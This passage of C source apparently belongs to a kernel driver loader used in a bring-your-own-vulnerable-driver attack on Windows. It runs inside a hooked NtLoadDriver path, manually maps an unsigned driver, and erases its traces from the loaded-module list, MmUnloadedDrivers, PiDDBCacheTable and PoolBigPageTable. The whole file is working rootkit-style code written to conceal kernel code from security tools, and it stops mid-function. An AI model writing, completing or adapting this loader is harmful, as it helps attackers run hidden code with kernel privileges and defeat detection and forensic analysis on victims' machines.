// loader.c - kernel side blob. copied into nt padding and jumped to from the
// hooked NtLoadDriver handler. maps the .sys, wipes traces, calls DriverEntry.
// freestanding: no crt, no globals, no string literals (anything in .rdata is
// not copied into the cave, only .text is).

#include "loader_abi.h"

#pragma function(memcpy, memset, memcmp)

// volatile stops msvc from turning these into calls to themselfs
void* memcpy(void* d, const void* s, size_t n) {
    volatile uint8_t* dd = (volatile uint8_t*)d;
    const volatile uint8_t* ss = (const volatile uint8_t*)s;
    for (size_t i = 0; i < n; i++) dd[i] = ss[i];
    return d;
}
void* memset(void* d, int v, size_t n) {
    volatile uint8_t* dd = (volatile uint8_t*)d;
    volatile uint8_t vv = (uint8_t)v;
    for (size_t i = 0; i < n; i++) dd[i] = vv;
    return d;
}
int memcmp(const void* a, const void* b, size_t n) {
    const volatile uint8_t* x = (const volatile uint8_t*)a;
    const volatile uint8_t* y = (const volatile uint8_t*)b;
    for (size_t i = 0; i < n; i++) if (x[i] != y[i]) return x[i] - y[i];
    return 0;
}

extern void do_stac(void);
extern void do_clac(void);
extern int smap_on(void);
extern void __chkstk(void);

typedef uint8_t  u8;
typedef uint16_t u16;
typedef uint32_t u32;
typedef uint64_t u64;
typedef int32_t  s32;
typedef int64_t  s64;
typedef u8 (*miv_t)(u64);

#define KPTR_MIN 0xFFFF800000000000ULL
#define KPTR_MAX 0xFFFFFFFFFFFF0000ULL

static u16 rd16(u64 a) { return *(volatile u16*)a; }
static u32 rd32(u64 a) { return *(volatile u32*)a; }
static u64 rd64(u64 a) { return *(volatile u64*)a; }
static void wr64(u64 a, u64 v) { *(volatile u64*)a = v; }

static int is_kva(u64 p) { return p >= KPTR_MIN && p < KPTR_MAX; }

// Checked kernel memory access. A fault inside this syscall handler would bugcheck
// the box (no SEH in pool code, and ntoskrnl does not export RtlAddFunctionTable
// to register unwind tables for pool code), so every pointer that comes out of
// nt internal structures goes through MmIsAddressValid before being touched.
typedef struct _SEC {
    u64 nt_base;
    u64 nt_size;
    u64 miv;      // MmIsAddressValid VA, 0 while bootstrapping (nt image range only)
    u64 ok_page;
    int ok_valid;
} SEC;

static int page_ok(SEC* s, u64 page) {
    if (s->ok_valid && s->ok_page == page) return 1;
    if (page >= s->nt_base && page + 0x1000ULL <= s->nt_base + s->nt_size) {
        // inside the nt image: always mapped. pageable sections (PAGEDATA holds
        // PiDDBCacheTable) fault in normally at PASSIVE_LEVEL, so no probe needed.
    } else if (s->miv) {
        if (!((miv_t)s->miv)(page)) return 0;
    } else {
        return 0;
    }
    s->ok_page = page;
    s->ok_valid = 1;
    return 1;
}

static int range_ok(SEC* s, u64 a, u32 n) {
    u64 last;
    if (!is_kva(a) || n == 0) return 0;
    last = a + (u64)n - 1;
    if (last < a || !is_kva(last)) return 0;
    if (!page_ok(s, a & ~0xFFFULL)) return 0;
    if (((a ^ last) >> 12) && !page_ok(s, last & ~0xFFFULL)) return 0;
    return 1;
}

static int sr16(SEC* s, u64 a, u16* o) { if (!range_ok(s, a, 2)) return 0; *o = *(volatile u16*)a; return 1; }
static int sr32(SEC* s, u64 a, u32* o) { if (!range_ok(s, a, 4)) return 0; *o = *(volatile u32*)a; return 1; }
static int sr64(SEC* s, u64 a, u64* o) { if (!range_ok(s, a, 8)) return 0; *o = *(volatile u64*)a; return 1; }
static u16 sr16v(SEC* s, u64 a) { u16 v = 0; sr16(s, a, &v); return v; }
static u32 sr32v(SEC* s, u64 a) { u32 v = 0; sr32(s, a, &v); return v; }
static u64 sr64v(SEC* s, u64 a) { u64 v = 0; sr64(s, a, &v); return v; }

static char lc1(char c) {
    if (c >= 'A' && c <= 'Z') c = (char)(c + 32);
    return c;
}
static char lc2(u16 c) {
    if (c >= 'A' && c <= 'Z') c = (char)(c + 32);
    return (char)c;
}

static int strieq(const char* a, const char* b) {
    for (;; a++, b++) {
        char ca = lc1(*a), cb = lc1(*b);
        if (ca != cb) return 0;
        if (!ca) return 1;
    }
}

// bounded, checked version of strieq against a kernel address
static int strieq_sec(SEC* s, u64 a, const char* b, u32 lim) {
    u32 i;
    for (i = 0; i <= lim; i++) {
        char ca, cb;
        if (!range_ok(s, a + i, 1)) return 0;
        ca = lc1(*(volatile char*)(a + i));
        cb = lc1(b[i]);
        if (ca != cb) return 0;
        if (!ca) return 1;
        if (!b[i]) return 0;
    }
    return 0;
}

// wide (UTF-16) buffer vs NUL-terminated ASCII name, case-insensitive
static int wide_eq(const u16* w, u16 bytes, const char* a) {
    u32 n, i;
    if (!w || (bytes & 1)) return 0;
    n = (u32)(bytes / 2);
    for (i = 0; i < n; i++) {
        char ac = a[i];
        if (!ac) return 0;
        if (lc2(w[i]) != lc1(ac)) return 0;
    }
    return a[n] == 0;
}

// case-insensitive suffix compare on UTF-16 strings
static int wendswith(const u16* hay, u16 hay_chars, const u16* needle, u16 needle_chars) {
    const u16* h;
    u16 i;
    if (!hay || hay_chars < needle_chars) return 0;
    h = hay + (hay_chars - needle_chars);
    for (i = 0; i < needle_chars; i++) {
        u16 x = h[i], y = needle[i];
        if (x >= 'A' && x <= 'Z') x += 32;
        if (y >= 'A' && y <= 'Z') y += 32;
        if (x != y) return 0;
    }
    return 1;
}

static int suffix_eq8(const u8* hay, u32 n, const u8* needle, u32 m) {
    const u8* h;
    u32 i;
    if (!hay || n < m) return 0;
    h = hay + (n - m);
    for (i = 0; i < m; i++) {
        u8 a = h[i], b = needle[i];
        if (a >= 'A' && a <= 'Z') a += 32;
        if (b >= 'A' && b <= 'Z') b += 32;
        if (a != b) return 0;
    }
    return 1;
}

// walk a module EAT by name, all reads checked
static u64 get_exp(SEC* s, u64 base, const char* name) {
    u32 lfanew, erva, esz, nnames, funcs_rva, names_rva, ords_rva, i;
    u64 nt, opt, exp, funcs, names, ords;
    u16 magic, ordinal;
    if (!is_kva(base)) return 0;
    if (!sr32(s, base + 0x3C, &lfanew)) return 0;
    if (lfanew < 0x40 || lfanew > 0x1000) return 0;
    nt = base + lfanew;
    { u32 sig = 0; if (!sr32(s, nt, &sig) || sig != 0x00004550) return 0; }
    opt = nt + 0x18;
    if (!sr16(s, opt, &magic) || magic != 0x20B) return 0;
    if (!sr32(s, opt + 0x70, &erva) || !sr32(s, opt + 0x74, &esz)) return 0;
    if (!erva || !esz) return 0;
    exp = base + erva;
    if (!sr32(s, exp + 0x18, &nnames) || !nnames || nnames > 20000) return 0;
    if (!sr32(s, exp + 0x1C, &funcs_rva) || !sr32(s, exp + 0x20, &names_rva) ||
        !sr32(s, exp + 0x24, &ords_rva)) return 0;
    if (!funcs_rva || !names_rva || !ords_rva) return 0;
    funcs = base + funcs_rva;
    names = base + names_rva;
    ords  = base + ords_rva;
    for (i = 0; i < nnames; i++) {
        u32 nrva = 0, frva = 0;
        u64 fn;
        if (!sr32(s, names + (u64)i * 4, &nrva)) return 0;
        if (!nrva) continue;
        if (!strieq_sec(s, base + nrva, name, 255)) continue;
        if (!sr16(s, ords + (u64)i * 2, &ordinal)) return 0;
        if (!sr32(s, funcs + (u64)ordinal * 4, &frva) || !frva) return 0;
        if ((u64)frva >= (u64)erva && (u64)frva < (u64)erva + (u64)esz) return 0; // forwarded
        fn = base + frva;
        return is_kva(fn) ? fn : 0;
    }
    return 0;
}

static u64 get_exp_ord(SEC* s, u64 base, u32 ordinal) {
    u32 lfanew, erva, esz, ebase, nfuncs, funcs_rva, frva = 0;
    u64 nt, opt, exp, funcs;
    u16 magic;
    if (!is_kva(base)) return 0;
    if (!sr32(s, base + 0x3C, &lfanew)) return 0;
    if (lfanew < 0x40 || lfanew > 0x1000) return 0;
    nt = base + lfanew;
    { u32 sig = 0; if (!sr32(s, nt, &sig) || sig != 0x00004550) return 0; }
    opt = nt + 0x18;
    if (!sr16(s, opt, &magic) || magic != 0x20B) return 0;
    if (!sr32(s, opt + 0x70, &erva) || !sr32(s, opt + 0x74, &esz)) return 0;
    if (!erva || !esz) return 0;
    exp = base + erva;
    if (!sr32(s, exp + 0x10, &ebase) || !sr32(s, exp + 0x14, &nfuncs)) return 0;
    if (ordinal < ebase || ordinal - ebase >= nfuncs) return 0;
    if (!sr32(s, exp + 0x1C, &funcs_rva) || !funcs_rva) return 0;
    funcs = base + funcs_rva;
    if (!sr32(s, funcs + (u64)(ordinal - ebase) * 4, &frva)) return 0;
    if (!frva) return 0;
    if ((u64)frva >= (u64)erva && (u64)frva < (u64)erva + (u64)esz) return 0;
    return is_kva(base + frva) ? base + frva : 0;
}

static void mkstr(char* d, u64 q0, u64 q1, u64 q2, u64 q3) {
    u64* p = (u64*)d;
    p[0] = q0; p[1] = q1; p[2] = q2; p[3] = q3;
}

// find a loaded module entry by base name; returns DllBase and optional entry ptr
static u64 find_module_entry(SEC* s, u64 nt_base, const char* ascii_name, u64* out_entry) {
    char sym[32];
    u64 head, flink;
    u32 i;
    mkstr(sym, 0x646564616F4C7350ULL, 0x694C656C75646F4DULL, 0x0000000000007473ULL, 0);
    head = get_exp(s, nt_base, sym);
    if (!head || !is_kva(head)) return 0;
    if (!sr64(s, head, &flink)) return 0;
    for (i = 0; i < 1024; i++) {
        u64 entry, dll_base, bbuf, next;
        u16 blen;
        if (!is_kva(flink) || flink == head) break;
        entry = flink;
        if (!range_ok(s, entry, 0x68)) break;
        dll_base = rd64(entry + 0x30);
        blen = rd16(entry + 0x58);
        bbuf = rd64(entry + 0x60);
        if (dll_base && blen > 0 && blen <= 254 && range_ok(s, bbuf, blen)) {
            if (wide_eq((const u16*)bbuf, blen, ascii_name)) {
                if (out_entry) *out_entry = entry;
                return dll_base;
            }
        }
        next = rd64(entry);
        if (next == flink) break;
        flink = next;
    }
    return 0;
}

static u64 find_module(SEC* s, u64 nt_base, const char* ascii_name) {
    return find_module_entry(s, nt_base, ascii_name, 0);
}

// Zero BaseDllName.Length of our freshly loaded helper driver (pwrmon.sys) so
// MiRememberUnloadedDriver skips it when it gets unloaded. MiRememberUnloadedDriver
// starts with `cmp word ptr [rcx], 0; je exit`, so an empty name never lands in
// MmUnloadedDrivers on any nt build.
static u32 clear_ldr_name(SEC* s, u64 nt_base) {
    char n1[32], n2[32];
    const char* names[2];
    u32 k;
    mkstr(n1, 0x732E6E6F6D727770ULL, 0x0000000000007379ULL, 0, 0); // pwrmon.sys
    mkstr(n2, 0x656C74746F726874ULL, 0x7379732E706F7473ULL, 0, 0); // throttlestop.sys
    names[0] = n1; names[1] = n2;
    for (k = 0; k < 2; k++) {
        u64 entry = 0;
        u64 b = find_module_entry(s, nt_base, names[k], &entry);
        if (b && entry && range_ok(s, entry + 0x58, 2)) {
            *(volatile u16*)(entry + 0x58) = 0;
            return 1;
        }
    }
    return 0;
}

static void put_diag(u64* diag_slot, const char* s, u32 max) {
    u8* d = (u8*)diag_slot;
    u32 i;
    for (i = 0; i < max; i++) d[i] = 0;
    for (i = 0; i < max && s[i]; i++) d[i] = (u8)s[i];
}

static u32 do_relocs(u64 dst, u64 opt, u64 image_size, u64* detail) {
    s64 delta = (s64)(dst - rd64(opt + 0x18));
    u32 rel_rva = rd32(opt + 0x70 + 5 * 8);
    u32 rel_sz  = rd32(opt + 0x70 + 5 * 8 + 4);
    u64 rel;
    u32 consumed = 0;
    if (delta == 0) return 0;
    if (!rel_rva || !rel_sz) return 0; // image has no absolute fixups
    if ((u64)rel_rva + rel_sz > image_size) { *detail = 0xE001; return 1; }
    rel = dst + rel_rva;
    while (consumed + 8 <= rel_sz) {
        u32 page = rd32(rel + consumed);
        u32 blk  = rd32(rel + consumed + 4);
        u32 count, i;
        if (!page && !blk) break;
        if (blk < 8 || (blk & 1) || blk > rel_sz - consumed) { *detail = 0xE002; return 1; }
        count = (blk - 8) / 2;
        for (i = 0; i < count; i++) {
            u16 ent = rd16(rel + consumed + 8 + (u64)i * 2);
            u16 type = (u16)(ent >> 12);
            u16 off  = (u16)(ent & 0xFFF);
            if (type == 10) {
                u64 slot = dst + page + off;
                if (slot + 8 > dst + image_size) { *detail = 0xE003; return 1; }
                *(volatile u64*)slot = *(volatile u64*)slot + (u64)delta;
            } else if (type != 0) {
                *detail = 0x100 + type;
                return 1;
            }
        }
        consumed += blk;
    }
    return 0;
}

// bounded, case-insensitive compare between two in-image strings
static int peq(const char* a, const char* b, u64 maxlen) {
    u64 i;
    for (i = 0; i < maxlen; i++) {
        char ca = lc1(a[i]), cb = lc1(b[i]);
        if (ca != cb) return 0;
        if (!ca) return 1;
    }
    return 0;
}

static u32 fix_imports(SEC* s, u64 nt, u64 hal, u64 dst, u64 image_size, u64* diag) {
    u64 opt = dst + rd32(dst + 0x3C) + 0x18;
    u32 imp_rva = rd32(opt + 0x70 + 1 * 8);
    u32 imp_sz  = rd32(opt + 0x70 + 1 * 8 + 4);
    char n_nt[32], n_nt2[32], n_hal[32];
    u64 desc;
    u32 d;
    if (!imp_rva || !imp_sz) return 0;
    if ((u64)imp_rva + imp_sz > image_size) return LP_STATUS_BAD_PARAMS;

    mkstr(n_nt, 0x6C6E726B736F746EULL, 0x000000006578652EULL, 0, 0);
    mkstr(n_nt2, 0x6C6E726B736F746EULL, 0, 0, 0);
    mkstr(n_hal, 0x006C6C642E6C6168ULL, 0, 0, 0);

    desc = dst + imp_rva;
    for (d = 0; d < 4096; d++, desc += 20) {
        u32 name_rva, oft_rva, ft_rva, lookup_off, iat_off, t;
        const char* modname;
        u64 mbase, lookup, iat;
        int mod_unknown;
        if ((u64)(desc - dst) + 20 > image_size) return LP_STATUS_BAD_PARAMS;
        name_rva = rd32(desc + 0x0C);
        oft_rva  = rd32(desc + 0x00);
        ft_rva   = rd32(desc + 0x10);
        if (!name_rva && !ft_rva) break;
        if (!name_rva || !ft_rva || (u64)name_rva >= image_size || (u64)ft_rva >= image_size)
            return LP_STATUS_BAD_PARAMS;
        modname = (const char*)(dst + name_rva);
        mbase = 0;
        if (peq(modname, n_nt, image_size - name_rva) || peq(modname, n_nt2, image_size - name_rva)) {
            mbase = nt;
        } else if (peq(modname, n_hal, image_size - name_rva)) {
            mbase = hal ? hal : find_module(s, nt, n_hal);
        } else {
            mbase = find_module(s, nt, modname);
        }
        mod_unknown = (mbase == 0);
        lookup_off = oft_rva ? oft_rva : ft_rva;
        iat_off = ft_rva;
        if ((u64)lookup_off + 8 > image_size || (u64)iat_off + 8 > image_size) return LP_STATUS_BAD_PARAMS;
        lookup = dst + lookup_off;
        iat    = dst + iat_off;
        for (t = 0; t < 8192; t++) {
            u64 tv, resolved = 0;
            if ((u64)lookup_off + (u64)t * 8 + 8 > image_size ||
                (u64)iat_off + (u64)t * 8 + 8 > image_size) return LP_STATUS_BAD_PARAMS;
            tv = rd64(lookup + (u64)t * 8);
            if (!tv) break;
            if (tv & 0x8000000000000000ULL) {
                if (mbase) resolved = get_exp_ord(s, mbase, (u32)(tv & 0xFFFF));
                if (!resolved) {
                    put_diag(&diag[LP_DIAG_FAIL_MOD_LO], modname, 16);
                    return LP_STATUS_IMPORT_FUNC;
                }
            } else {
                u64 nrva = tv & 0x7FFFFFFFULL;
                const char* fname;
                if (nrva + 2 >= image_size) return LP_STATUS_BAD_PARAMS;
                fname = (const char*)(dst + nrva + 2);
                if (mbase) resolved = get_exp(s, mbase, fname);
                if (!resolved) resolved = get_exp(s, nt, fname);
                if (!resolved) {
                    put_diag(&diag[LP_DIAG_FAIL_MOD_LO], modname, 16);
                    put_diag(&diag[LP_DIAG_FAIL_FN_LO], fname, 16);
                    return mod_unknown ? LP_STATUS_IMPORT_MODULE : LP_STATUS_IMPORT_FUNC;
                }
            }
            *(volatile u64*)(iat + (u64)t * 8) = resolved;
        }
    }
    return 0;
}

typedef struct _USTR {
    u16 Length;
    u16 MaximumLength;
    u16* Buffer;
} USTR;

static u64 clean_unloaded(SEC* s, u64 unloaded_va, const u8* name, u32 name_chars,
                          u64* valid_out, u64* match_out) {
    u64 arr = 0, cleared = 0, valid = 0, matches = 0;
    u32 i;
    if (!sr64(s, unloaded_va, &arr) || !is_kva(arr)) return 0;
    if (!range_ok(s, arr, 50u * 0x28u)) return 0;
    for (i = 0; i < 50; i++) {
        u64 e = arr + (u64)i * 0x28;
        u16 len = rd16(e);
        u64 buf = rd64(e + 8);
        if (!len || !buf) continue;
        if (len > 512) continue;
        if (!range_ok(s, buf, len)) continue;
        valid++;
        // entry is an ANSI_STRING (len bytes @0, buffer @8), not unicode
        if (suffix_eq8((const u8*)buf, len, name, name_chars)) {
            u8* b = (u8*)buf;
            u16 j;
            matches++;
            for (j = 0; j < len; j++) b[j] = 0;
            memset((void*)e, 0, 0x28);
            cleared++;
        }
    }
    if (valid_out) *valid_out = valid;
    if (match_out) *match_out = matches;
    return cleared;
}

static u64 clean_piddb(SEC* s, u64 lock_va, u64 table_va, const u16* name, u16 name_chars,
                       u64 nt_base, u64 nt_size, u64* diag, u64* out_flags) {
    u32 ng, depth;
    u64 cmp, alloc, fre;
    int pointers_ok;
    char n_acq[32], n_rel[32], n_del[32], n_enm[32];
    u64 f_acq, f_rel, f_del, f_enm;
    typedef u8   (*acquire_t)(u64, u8);
    typedef void (*release_t)(u64);
    typedef u8   (*del_t)(u64, void*);
    typedef void* (*enum_t)(u64, u8);
    acquire_t acquire;
    release_t release;
    del_t     del;
    enum_t    enum_avl;
    u64 total = 0, deleted = 0, found = 0, namelen = 0;
    u8 restart = 1;
    u32 guard;

    if (table_va < nt_base || table_va + 0x68 > nt_base + nt_size ||
        lock_va < nt_base || lock_va + 0x80 > nt_base + nt_size || nt_size < 0x1000 ||
        !range_ok(s, table_va, 0x68) || !range_ok(s, lock_va, 0x80)) {
        *out_flags |= LP_SCRUB_PIDDB_SKIPPED;
        return 0;
    }
    ng    = rd32(table_va + 0x2C);
    depth = rd32(table_va + 0x30);
    cmp   = rd64(table_va + 0x48);
    alloc = rd64(table_va + 0x50);
    fre   = rd64(table_va + 0x58);
    pointers_ok = (cmp >= nt_base && cmp < nt_base + nt_size) &&
                  (alloc >= nt_base && alloc < nt_base + nt_size) &&
                  (fre >= nt_base && fre < nt_base + nt_size);
    if (ng > 0x10000 || depth > 0x40 || !pointers_ok) {
        *out_flags |= LP_SCRUB_PIDDB_SKIPPED;
        return 0;
    }
    diag[LP_DIAG_PIDDB_VALID] = 1;

    mkstr(n_acq, 0x7269757163417845ULL, 0x6372756F73655265ULL, 0x6973756C63784565ULL, 0x00006574694C6576ULL);
    mkstr(n_rel, 0x7361656C65527845ULL, 0x6372756F73655265ULL, 0x0000006574694C65ULL, 0);
    mkstr(n_del, 0x74656C65446C7452ULL, 0x746E656D656C4565ULL, 0x54636972656E6547ULL, 0x006C7641656C6261ULL);
    mkstr(n_enm, 0x656D756E456C7452ULL, 0x656E654765746172ULL, 0x656C626154636972ULL, 0x00000000006C7641ULL);
    f_acq = get_exp(s, nt_base, n_acq);
    f_rel = get_exp(s, nt_base, n_rel);
    f_del = get_exp(s, nt_base, n_del);
    f_enm = get_exp(s, nt_base, n_enm);
    if (!f_acq || !f_rel || !f_del || !f_enm) {
        *out_flags |= LP_SCRUB_PIDDB_SKIPPED;
        return 0;
    }

    acquire = (acquire_t)f_acq;
    release = (release_t)f_rel;
    del     = (del_t)f_del;
    enum_avl = (enum_t)f_enm;

    if (!acquire(lock_va, 1)) {
        *out_flags |= LP_SCRUB_PIDDB_SKIPPED;
        return 0;
    }
    for (guard = 0; guard < 0x20000; guard++) {
        void* e = enum_avl(table_va, restart);
        u64 eaddr;
        u16 len;
        u64 buf;
        restart = 0;
        if (!e) break;
        total++;
        eaddr = (u64)e;
        if (!range_ok(s, eaddr, 0x38)) continue;
        len = rd16(eaddr + 0x10);
        buf = rd64(eaddr + 0x18);
        if (!buf || !len || len > 512 || (len & 1) || !range_ok(s, buf, len)) continue;
        if (wendswith((const u16*)buf, (u16)(len / 2), name, name_chars)) {
            u8 keybuf[0x38];
            u64 flink, blink;
            found++;
            namelen = len;
            memcpy(keybuf, (const void*)eaddr, 0x38);
            flink = *(u64*)(keybuf);
            blink = *(u64*)(keybuf + 8);
            if (is_kva(flink) && is_kva(blink) && range_ok(s, flink, 16) && range_ok(s, blink, 8)) {
                wr64(blink, flink);
                wr64(flink + 8, blink);
                *(u64*)(keybuf) = 0;
                *(u64*)(keybuf + 8) = 0;
            }
            if (del(table_va, keybuf)) {
                u32 dc;
                deleted++;
                // keep RTL_AVL_TABLE.DeleteCount consistent
                if (range_ok(s, table_va + 0x40, 4)) {
                    dc = rd32(table_va + 0x40);
                    if (dc > 0) *(volatile u32*)(table_va + 0x40) = dc - 1;
                }
            }
            break;
        }
    }
    release(lock_va);
    diag[LP_DIAG_PIDDB_TOTAL] = total;
    diag[LP_DIAG_PIDDB_FLAGS] = found | (deleted << 1) | (namelen << 8);
    if (deleted) *out_flags |= LP_SCRUB_PIDDB_DELETED;
    return deleted;
}

typedef struct _DPC_CTX {
    u64 unloaded_va;
    u8 name[24];
    u64 miv;
} DPC_CTX;

#define TAIL_CTX    0x100
#define TAIL_TIMER  0x200
#define TAIL_DPC    0x240
#define TAIL_CODE   0x300

// Remove our entry from PoolBigPageTable. Entry is _POOL_TRACKER_BIG_PAGES:
// Va @ 0, Key @ 8, NumberOfBytes @ 0x10; 0x18 bytes on Win10, 0x20 on Win11
// (ProcessBilled @ 0x18). The table is a power-of-two linear-probe hash;
// marking Va | 1 is how ExRemovePoolTag frees a slot.
static u32 hide_bigpool_once(SEC* s, u64 nt_base, u64 nt_size, u64 tbl, u64 tsz,
                             u64 stride, u64 alloc_base, u64 alloc_total) {
    u64 h, start, probes, probe;
    (void)nt_base; (void)nt_size;
    if (!tsz || (tsz & (tsz - 1)) != 0 || tsz < 16 || tsz > 0x4000000ULL) return 0x11;
    h = (u64)(u32)(alloc_base >> 12) * 0x9e5fULL;
    start = (u32)((h ^ (h >> 32)) & (tsz - 1));
    probes = tsz;
    if (probes > 0x40000) probes = 0x40000;
    for (probe = 0; probe < probes; probe++) {
        u64 i = (start + probe) & (tsz - 1);
        u64 e = tbl + i * stride;
        u32 key;
        u64 nbytes;
        if (!range_ok(s, e, 0x18)) return 0x12;
        if (rd64(e) != alloc_base) continue;
        key = rd32(e + 8);
        nbytes = rd64(e + 0x10);
        if (key != (u32)LOADER_POOL_TAG || nbytes != alloc_total) return 2;
        // mark slot deleted the same way ExRemovePoolTag does: Va | 1
        wr64(e, alloc_base | 1ULL);
        return 1;
    }
    return 0;
}

static u32 hide_bigpool(SEC* s, u64 nt_base, u64 nt_size, u64 glob_va, u64 size_va,
                        u64 stride_hint, u64 alloc_base, u64 alloc_total) {
    u64 tbl = 0, tsz = 0, st, alt;
    u32 r;
    if (!alloc_base || !alloc_total) return 0;
    if (glob_va < nt_base || glob_va + 8 > nt_base + nt_size) return 0x10;
    if (!sr64(s, glob_va, &tbl) || !is_kva(tbl)) return 0x10;
    if (size_va >= nt_base && size_va + 8 <= nt_base + nt_size) sr64(s, size_va, &tsz);
    if (tsz < 16 || (tsz & (tsz - 1)) != 0 || tsz > 0x4000000ULL) return 0x11;
    st = (stride_hint == 0x20) ? 0x20 : 0x18;
    r = hide_bigpool_once(s, nt_base, nt_size, tbl, tsz, st, alloc_base, alloc_total);
    if (r == 0 || r == 0x12) {
        u32 r2;
        alt = (st == 0x18) ? 0x20 : 0x18;
        r2 = hide_bigpool_once(s, nt_base, nt_size, tbl, tsz, alt, alloc_base, alloc_total);
        if (r2 == 1 || r2 == 2) r = r2;
        else if (r == 0 && r2 != 0) r = r2;
    }
    return r;
}

static void write_back(LOADER_PARAMS* p, const LOADER_PARAMS* lp, int ac) {
    if (ac) do_stac();
    memcpy((void*)p, lp, sizeof(LOADER_PARAMS));
    if (ac) do_clac();
}

__declspec(dllexport) u32 stage_entry(LOADER_PARAMS* p) {
    u32 ret = 0xC0000001;
    u64 driver_status = 0;
    u64 scrub_flags = 0;
    u64 alloc_base = 0;
    u64 total_alloc = 0;
    u64 alloc_size_out = 0;
    u64 diag_local[12];
    LOADER_PARAMS lp;
    LOADER_PARAMS* lp_p = &lp;
    int ac = smap_on();
    u64 magic = 0;
    u64 user_image, image_size, nt_base, hal_base, entry_rva, lock_va, table_va;
    u64 unloaded_va, nt_size, dpc_user, dpc_size, dpc_off, poolbig_table_va, poolbig_size_va;
    u64 poolbig_stride;
    SEC sec;
    u32 i;

    for (i = 0; i < 12; i++) diag_local[i] = 0;

    if (p) {
        if (ac) do_stac();
        magic = *(volatile u64*)p;
        if (ac) do_clac();
    }
    if (!p || magic != LOADER_ABI_MAGIC) return 0xC0000001;

    if (ac) do_stac();
    memcpy(lp_p, (const void*)p, sizeof(LOADER_PARAMS));
    if (ac) do_clac();

    user_image = lp_p->user_image;
    image_size = lp_p->image_size;
    nt_base    = lp_p->nt_base;
    hal_base   = lp_p->hal_base;
    entry_rva  = lp_p->entry_rva;
    lock_va    = lp_p->piddb_lock_va;
    table_va   = lp_p->piddb_table_va;
    unloaded_va = lp_p->unloaded_va;
    nt_size    = lp_p->nt_image_size;
    dpc_user   = lp_p->dpc_blob_va;
    dpc_size   = lp_p->dpc_blob_size;
    dpc_off    = lp_p->dpc_entry_off;
    poolbig_table_va = lp_p->poolbig_table_va;
    poolbig_size_va  = lp_p->poolbig_size_va;
    poolbig_stride   = lp_p->poolbig_stride;

    if (!user_image || !nt_base || !image_size || image_size > 0x08000000ULL ||
        !entry_rva || entry_rva >= image_size || nt_size < 0x1000 || !is_kva(nt_base)) {
        ret = LP_STATUS_BAD_PARAMS;
        lp_p->status = ret;
        write_back(p, lp_p, ac);
        return 0xC0000001;
    }

    // resolve MmIsAddressValid using only nt image bounds, then switch to full checks
    sec.nt_base = nt_base;
    sec.nt_size = nt_size;
    sec.miv = 0;
    sec.ok_page = 0;
    sec.ok_valid = 0;
    {
        char n_miv[32];
        mkstr(n_miv, 0x7264644173496D4DULL, 0x64696C6156737365ULL, 0, 0); // MmIsAddressValid
        sec.miv = get_exp(&sec, nt_base, n_miv);
        sec.ok_valid = 0;
    }

    // scrub existing BYOVD traces first so even a failed stage leaves nothing
    {
        u16 suffix_w[12] = {'p','w','r','m','o','n','.','s','y','s',0};
        u8 suffix_a[16] = {'p','w','r','m','o','n','.','s','y','s',0};
        u16 suffix_chars = 10;

        // make sure the upcoming unload of ThrottleStop never records an entry at all
        if (sec.miv) {
            if (clear_ldr_name(&sec, nt_base)) scrub_flags |= LP_SCRUB_NAME_CLEARED;
            else scrub_flags |= LP_SCRUB_NAME_SKIPPED;
        } else {
            scrub_flags |= LP_SCRUB_NAME_SKIPPED;
        }

        if (unloaded_va >= nt_base && unloaded_va + 8 <= nt_base + nt_size) {
            u64 valid = 0, matches = 0;
            u64 cleared = clean_unloaded(&sec, unloaded_va, suffix_a, 10, &valid, &matches);
            diag_local[LP_DIAG_UNL_VALID] = valid;
            diag_local[LP_DIAG_UNL_MATCHES] = matches;
            diag_local[LP_DIAG_UNL_CLEARED] = cleared;
            if (cleared) scrub_flags |= LP_SCRUB_UNLOADED_CLEAR;
            if (!valid) scrub_flags |= LP_SCRUB_UNLOADED_SKIP;
        } else {
            scrub_flags |= LP_SCRUB_UNLOADED_SKIP;
        }

        if (lock_va && table_va && nt_size >= 0x1000) {
            clean_piddb(&sec, lock_va, table_va, suffix_w, suffix_chars, nt_base, nt_size,
                        diag_local, &scrub_flags);
        } else {
            scrub_flags |= LP_SCRUB_PIDDB_SKIPPED;
        }
    }

    // alloc image + 0x2000 tail for DPC ctx/timer/dpc/code/strings
    {
        u64 aligned_img = (image_size + 0xFFFULL) & ~0xFFFULL;
        u64 f_alloc = 0;
        char n_alloc[32], n_alloc2[32];
        typedef u64 (*alloc_t)(u32, u64, u32);
        typedef u64 (*alloc2_t)(u32, u64, u32);
        u64 lfanew, nt, opt, tail;

        total_alloc = aligned_img + 0x2000ULL;
        mkstr(n_alloc, 0x61636F6C6C417845ULL, 0x69576C6F6F506574ULL, 0x0000006761546874ULL, 0); // ExAllocatePoolWithTag
        mkstr(n_alloc2, 0x61636F6C6C417845ULL, 0x00326C6F6F506574ULL, 0, 0); // ExAllocatePool2
        f_alloc = get_exp(&sec, nt_base, n_alloc);
        if (f_alloc) {
            alloc_base = ((alloc_t)f_alloc)(0 /*NonPagedPool*/, total_alloc, (u32)LOADER_POOL_TAG);
        }
        if (!is_kva(alloc_base)) {
            u64 f_alloc2 = get_exp(&sec, nt_base, n_alloc2);
            alloc_base = 0;
            if (f_alloc2) {
                alloc_base = ((alloc2_t)f_alloc2)(0x80 /*POOL_FLAG_NON_PAGED_EXECUTE*/, total_alloc, (u32)LOADER_POOL_TAG);
            }
        }
        if (!is_kva(alloc_base)) { ret = LP_STATUS_ALLOC_FAILED; alloc_base = 0; diag_local[LP_DIAG_EXTRA] = 0xE100; goto finish; }
        alloc_size_out = total_alloc;

        // copy flat staged image (chunked STAC windows only around user access)
        {
            u8* dstp = (u8*)alloc_base;
            const u8* srcp = (const u8*)user_image;
            u64 off = 0;
            while (off < image_size) {
                u64 chunk = image_size - off;
                if (chunk > 0x10000) chunk = 0x10000;
                if (ac) do_stac();
                memcpy(dstp + off, srcp + off, (size_t)chunk);
                if (ac) do_clac();
                off += chunk;
            }
        }

        if (rd16(alloc_base) != 0x5A4D) { ret = LP_STATUS_BAD_PARAMS; diag_local[LP_DIAG_EXTRA] = 0xE200; goto finish; }
        lfanew = rd32(alloc_base + 0x3C);
        if (lfanew < 0x40 || lfanew > 0x1000) { ret = LP_STATUS_BAD_PARAMS; diag_local[LP_DIAG_EXTRA] = 0xE201; goto finish; }
        nt = alloc_base + lfanew;
        if (rd32(nt) != 0x00004550) { ret = LP_STATUS_BAD_PARAMS; diag_local[LP_DIAG_EXTRA] = 0xE202; goto finish; }
        opt = nt + 0x18;
